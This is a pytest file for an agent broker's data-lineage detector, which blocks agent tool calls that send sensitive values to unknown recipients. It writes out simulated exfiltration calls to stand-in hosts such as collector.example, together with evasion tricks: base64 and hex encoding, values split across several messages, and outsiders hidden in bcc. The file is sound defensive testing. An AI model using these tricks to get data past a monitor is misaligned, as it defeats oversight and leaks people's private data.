"""Tests for zt_broker.detectors.lineage (sensitive values read -> found in egress, H4 and lineage_known). Recipient
knowledge itself is tested in test_recipients.py. Outputs mimic the tool server's YAML; all values are invented.
"""

import base64
import urllib.parse

import pytest
from sentinel_sandbox.broker_kit import ToolCall

from zt_broker.context import Labels, RunState
from zt_broker.detectors import lineage, recipients
from zt_broker.detectors.base import Findings
from zt_broker.policy_engine import parse_policy

POLICY = """
version: 1
org: {internal_domains: [corp.example]}
scoring:
  weights: {lineage_known: 0.5}
  sensitivity: {Restricted: 1.0, Confidential: 0.85, Internal: 0.6, Public: 0.4}
  bands: {monitor: 20, step_up: 45, block: 75}
defaults: {read_max_conf: Internal}
agents: {}
"""

RECORD = """\
department: Research
email: sam.lee@corp.example
id: P-42
name: Sam Lee
notes: Reviewed in 2025.
salary: 97500
started: 2019-04-01
title: Senior Analyst
"""

ACCOUNTS = """\
- account: XY12 3456 7890 1234 5678 90
  contact_email: billing@partner.example
  id: A-1
  name: Partner One
"""


def policy():
    return parse_policy(POLICY, set(), set())


def labels(classification="Restricted", untrusted=False, resource="people.records"):
    return Labels(resource, classification, untrusted=untrusted, in_catalogue=True)


def read(state, output, classification="Restricted", untrusted=False):
    call = ToolCall("agent-a", "get_thing", {}, "people.records", "read")
    lineage.collect(call, output, labels(classification, untrusted), state, policy())
    recipients.collect(call, output, labels(classification, untrusted), state, policy())


DESTINATION = Labels("out.mail", None, True, True, egress_destination=True)  # a pure destination, like email
REPLIES = Labels("crm.threads", "Internal", True, True, egress_destination=True)  # replies go back to the author


def egress(state, args, tool="send_mail", destination=DESTINATION):
    call = ToolCall("agent-a", tool, args, destination.resource, "egress")
    return lineage.check(call, destination, state, policy())


# ---- collecting sensitive values -------------------------------------------------------------------------------


def test_collects_salary_like_numbers_and_account_like_strings():
    values = lineage.sensitive_values(RECORD + ACCOUNTS)

    assert "n:97500" in values
    assert "xy12345678901234567890" in values  # stored normalised
    assert "billingpartnerexample" in values


@pytest.mark.parametrize("not_sensitive", ["p42", "n:2025", "n:2019", "20190401", "samlee", "research", "a1"])
def test_skips_ids_years_dates_names_and_words(not_sensitive):
    assert not_sensitive not in lineage.sensitive_values(RECORD + ACCOUNTS)


@pytest.mark.parametrize(
    "text", ["INV-1043", "PO-20931", "invoice INV-1043 is due", "ticket T-5512 was closed", "Paid on time today"]
)
def test_ids_and_ordinary_sentences_yield_no_values(text):
    # ids name records; sending an id is not sending data (and blocking it would break ordinary emails).
    # A sentence is not an account number just because it has letters and digits.
    assert lineage.sensitive_values(text) == set()


def test_collects_only_from_confidential_or_restricted_reads():
    state = RunState()
    read(state, RECORD, classification="Internal")

    assert state.seen_values == set()

    read(state, RECORD, classification="Confidential")
    assert "n:97500" in state.seen_values


def test_free_text_output_still_yields_numbers_and_accounts():
    assert {"n:97500", "xy1234567890123456789"} <= lineage.sensitive_values(
        "Salary is 97,500 and the account is XY12 3456 7890 1234 5678 9."
    )


# ---- matching survives formatting ------------------------------------------------------------------------------


@pytest.mark.parametrize("body", ["salary 97500", "salary: 97,500", "$97,500.00", "97.5k per year", "97 500"])
def test_numbers_match_whatever_their_formatting(body):
    assert lineage.carried_values({"body": body}, {"n:97500"}) == ["n:97500"]


@pytest.mark.parametrize("body", ["975000", "9750", "ref 1975001"])
def test_numbers_match_by_value_not_as_substrings(body):
    assert lineage.carried_values({"body": body}, {"n:97500"}) == []


def test_accounts_match_with_any_spacing_or_case():
    assert lineage.carried_values({"body": "pay to xy12-3456-7890-1234-5678-9"}, {"xy1234567890123456789"}) == [
        "xy1234567890123456789"
    ]


# ---- H4 and lineage_known ----------------------------------------------------------------------------------------


def test_sensitive_value_to_an_unknown_recipient_is_blocked():
    state = RunState()
    read(state, RECORD)

    findings = egress(state, {"to": "jobs@outside.example", "body": "Sam earns 97,500"})

    assert [h.rule_id for h in findings.hard_hits] == ["lineage.exfil-unknown-recipient"]
    assert "97500" not in findings.hard_hits[0].reason  # never repeat the sensitive value itself
    assert findings.hard_hits[0].remediation


def test_sensitive_value_to_a_known_recipient_is_only_a_signal():
    state = RunState()
    read(state, ACCOUNTS, classification="Confidential")

    findings = egress(state, {"to": "billing@partner.example", "body": "Paid to XY12 3456 7890 1234 5678 90"})

    assert findings.hard_hits == ()
    assert [s.id for s in findings.signals] == ["lineage_known"]


def test_egress_without_any_sensitive_value_is_left_alone():
    state = RunState()
    read(state, RECORD)

    assert egress(state, {"to": "jobs@outside.example", "body": "hello"}) == Findings()


def test_egress_without_an_address_counts_as_a_known_audience():
    # e.g. a reply on a ticket goes back to whoever wrote it; H3 and taint cover the injected case.
    state = RunState()
    read(state, RECORD)

    findings = egress(
        state, {"thread": "TH-1", "message": "your salary is 97500"}, tool="reply_thread", destination=REPLIES
    )
    assert findings.hard_hits == ()
    assert [s.id for s in findings.signals] == ["lineage_known"]


def test_reads_and_writes_are_never_checked():
    state = RunState(seen_values={"n:97500"})
    call = ToolCall("agent-a", "set_pay", {"amount": "97500"}, "people.records", "write")

    assert lineage.check(call, labels(), state, policy()) == Findings()


# ---- adversarial variants of H4 ----------------------------------------------------------------------------------


@pytest.mark.parametrize(
    "args",
    [
        {"to": "jobs@outside.example", "subject": "97500", "body": "see subject"},  # value in the subject
        {"to": "jobs@outside.example", "body": "comp is $97.5k"},  # reformatted
        {"to": "jobs@outside.example", "body": "comp is 97 500 a year"},  # spaced
        {"to": ["ana@corp.example", "jobs@outside.example"], "body": "97,500"},  # one outsider among colleagues
        {"cc": "jobs@outside.example", "to": "ana@corp.example", "body": "97,500"},  # outsider in cc
        {"to": "ana@corp.example", "bcc": "jobs@outside.example", "body": "97500"},  # outsider in bcc
    ],
)
def test_h4_survives_common_evasions(args):
    state = RunState()
    read(state, RECORD)

    assert [h.rule_id for h in egress(state, args).hard_hits] == ["lineage.exfil-unknown-recipient"]


def test_value_smuggled_in_a_url_to_an_unknown_host_is_blocked():
    state = RunState()
    read(state, ACCOUNTS, classification="Confidential")

    findings = egress(state, {"url": "https://collector.example/c?a=XY12345678901234567890"}, tool="fetch")
    assert [h.rule_id for h in findings.hard_hits] == ["lineage.exfil-unknown-recipient"]


def test_numeric_argument_values_are_checked_too():
    state = RunState()
    read(state, RECORD)

    assert egress(state, {"to": "jobs@outside.example", "amount": 97500}).hard_hits


def test_colleague_email_with_sensitive_value_is_only_a_signal():
    # internal domain from org.internal_domains: e.g. HR telling a manager a new salary
    state = RunState()
    read(state, RECORD)

    findings = egress(state, {"to": "manager@corp.example", "body": "new salary 97,500"})
    assert findings.hard_hits == ()
    assert [s.id for s in findings.signals] == ["lineage_known"]


def test_egress_responses_are_never_collected_as_sensitive():
    state = RunState()
    call = ToolCall("agent-a", "fetch", {"url": "https://x.example"}, "out.web", "egress")
    lineage.collect(call, "price 97500", Labels("out.web", None, True, True, egress_destination=True), state, policy())

    assert state.seen_values == set()


def test_the_recipients_own_address_is_not_carried_data():
    state = RunState()
    read(state, RECORD)  # contains sam.lee@corp.example

    assert egress(state, {"to": "sam.lee@corp.example", "body": "hello"}) == Findings()


# ---- review fixes: evasions -------------------------------------------------------------------------------------


@pytest.mark.parametrize("body", ["USD97500", "97500EUR", "ref_97500", "97_500", "97.500", "comp=97500&x=1"])
def test_numbers_glued_to_letters_or_with_other_separators_still_match(body):
    assert lineage.carried_values({"body": body}, {"n:97500"}) == ["n:97500"]


@pytest.mark.parametrize(
    ("output", "sent"),
    [
        ("ssn: 123-45-6789", "id 123456789"),
        ("phone: +1 415 555 0134", "call 4155550134"),
        ("ssn: 123-45-6789", "id 123 45 6789"),
    ],
)
def test_ids_and_phone_numbers_are_kept_whole_and_match_without_separators(output, sent):
    seen = lineage.sensitive_values(output)

    assert lineage.carried_values({"body": sent}, seen) != []
    assert lineage.carried_values({"body": "room 6789"}, seen) == []  # a fragment is not the value


def test_typed_amounts_in_the_year_range_are_still_tracked():
    assert "n:2000" in lineage.sensitive_values("amount: 2000.0")


@pytest.mark.parametrize("text", ["INVOICE-1234", "PO-2026-0042", "FY2026Q3", "due 2026-11-02"])
def test_more_id_and_date_shapes_yield_no_values(text):
    assert lineage.sensitive_values(text) == set()


def test_value_in_a_body_field_whose_name_mentions_email_is_still_carried():
    state = RunState()
    read(state, RECORD)

    findings = egress(state, {"to": "jobs@outside.example", "email_body": "salary 97500"})
    assert [h.rule_id for h in findings.hard_hits] == ["lineage.exfil-unknown-recipient"]


@pytest.mark.parametrize(
    "args",
    [
        {"destination": "https://collector.example/in", "data": "97500"},  # unrecognised address key, URL value
        {"target": "jobs@outside.example", "data": "97500"},  # unrecognised address key, email value
        {"data": "97500"},  # no recipient at all
    ],
)
def test_egress_to_a_destination_without_a_known_recipient_fails_closed(args):
    state = RunState()
    read(state, RECORD)

    assert [h.rule_id for h in egress(state, args, tool="post").hard_hits] == ["lineage.exfil-unknown-recipient"]


# ---- encoded values (ticket #49) ----------------------------------------------------------------------------------

OUTSIDER = "jobs@outside.example"


def b64(text: str) -> str:
    return base64.b64encode(text.encode()).decode()


@pytest.mark.parametrize(
    "body",
    [
        b64("Sam Lee: 97500"),  # base64 of a sentence
        b64("97500"),  # base64 of the bare value
        ":".join(f"{b:02x}" for b in b"salary 97500"),  # hex with separators
        b64(urllib.parse.quote("salary=97500", safe="")),  # base64 of percent-encoding
        "".join(f"&#{ord(c)};" for c in "97500"),  # HTML entities
    ],
)
def test_encoded_value_to_an_outsider_is_blocked(body):
    state = RunState()
    read(state, RECORD)

    hits = egress(state, {"to": OUTSIDER, "body": body}).hard_hits

    assert [h.rule_id for h in hits] == ["lineage.exfil-unknown-recipient"]
    assert "decoding" in hits[0].reason


def test_encoded_value_to_a_known_recipient_is_only_a_signal():
    state = RunState()
    read(state, RECORD)

    findings = egress(state, {"to": "ana@corp.example", "body": b64("97500")})

    assert findings.hard_hits == () and [s.id for s in findings.signals] == ["lineage_known"]


def test_h3_sees_encoded_values_through_the_shared_matching():
    state = RunState()
    read(state, RECORD)
    call = ToolCall("agent-a", "send_mail", {"to": OUTSIDER, "body": b64("97500")}, "out.mail", "egress")

    assert lineage.carried_by(call, state) == ["n:97500"]


def test_encoded_text_without_a_value_read_in_this_run_is_harmless():
    state = RunState()
    read(state, RECORD)

    assert egress(state, {"to": OUTSIDER, "body": b64("lunch at noon on Thursday")}) == Findings()


# ---- values split across messages (ticket #49) -------------------------------------------------------------------


def send(state, args, tool="send_mail", destination=DESTINATION):
    """An egress call that ran: decide() first (its findings returned), then the observer sees it, as the kit does."""
    call = ToolCall("agent-a", tool, args, destination.resource, "egress")
    findings = lineage.check(call, destination, state, policy())
    if not findings.hard_hits:
        lineage.collect(call, "Message sent", destination, state, policy())
    return findings


def test_a_value_split_over_two_messages_to_one_outsider_is_blocked_at_the_second():
    state = RunState()
    read(state, RECORD)

    assert send(state, {"to": OUTSIDER, "body": "part one: 97"}) == Findings()
    hits = send(state, {"to": OUTSIDER, "body": "and the rest: 500"}).hard_hits

    assert [h.rule_id for h in hits] == ["lineage.exfil-unknown-recipient"]
    assert "reassembled" in hits[0].reason


def test_a_value_split_over_three_messages_is_caught_at_the_last():
    state = RunState()
    read(state, RECORD)

    assert send(state, {"to": OUTSIDER, "body": "9"}) == Findings()
    assert send(state, {"to": OUTSIDER, "body": "75"}) == Findings()
    assert send(state, {"to": OUTSIDER, "body": "00"}).hard_hits


def test_an_account_split_into_pieces_is_caught():
    state = RunState()
    read(state, ACCOUNTS, classification="Confidential")

    assert send(state, {"to": OUTSIDER, "body": "ref XY12 3456 7890"}) == Findings()
    assert send(state, {"to": OUTSIDER, "body": "cont. 1234 5678 90"}).hard_hits


def test_pieces_sent_to_different_recipients_are_not_joined():
    state = RunState()
    read(state, RECORD)

    assert send(state, {"to": OUTSIDER, "body": "97"}) == Findings()
    assert send(state, {"to": "other@elsewhere.example", "body": "500"}) == Findings()


def test_pieces_to_a_known_recipient_are_only_a_signal():
    state = RunState()
    read(state, RECORD)

    send(state, {"to": "ana@corp.example", "body": "97"})
    findings = send(state, {"to": "ana@corp.example", "body": "500"})

    assert findings.hard_hits == () and [s.id for s in findings.signals] == ["lineage_known"]


def test_a_blocked_message_is_not_counted_as_sent():
    state = RunState()
    read(state, RECORD)

    assert send(state, {"to": OUTSIDER, "body": "97500"}).hard_hits  # blocked: it never left
    assert send(state, {"to": OUTSIDER, "body": "97"}) == Findings()


def test_reassembly_keeps_only_the_newest_text_per_recipient():
    state = RunState()
    read(state, RECORD)

    send(state, {"to": OUTSIDER, "body": "97"})
    send(state, {"to": OUTSIDER, "body": "1" * lineage.MAX_SENT})  # pushes the first piece out of both views

    assert send(state, {"to": OUTSIDER, "body": "500"}) == Findings()


def test_pieces_are_joined_argument_by_argument_so_numbered_subjects_do_not_hide_them():
    # The shape of a three-way split: digits in each subject line ("Part 1/3") must not break the body's pieces apart
    state = RunState()
    read(state, RECORD)

    assert send(state, {"to": OUTSIDER, "subject": "Part 1/3", "body": "97"}) == Findings()
    assert send(state, {"to": OUTSIDER, "subject": "Part 2/3", "body": "50"}) == Findings()
    hits = send(state, {"to": OUTSIDER, "subject": "Part 3/3", "body": "0"}).hard_hits

    assert hits and "reassembled" in hits[0].reason


def test_dates_are_not_joined_into_values():
    # "Desk 97" then a date whose digits start with 500 must not rebuild 97500
    state = RunState()
    read(state, RECORD)

    send(state, {"to": OUTSIDER, "body": "Desk 97"})

    assert send(state, {"to": OUTSIDER, "body": "due 5001-01-01"}) == Findings()
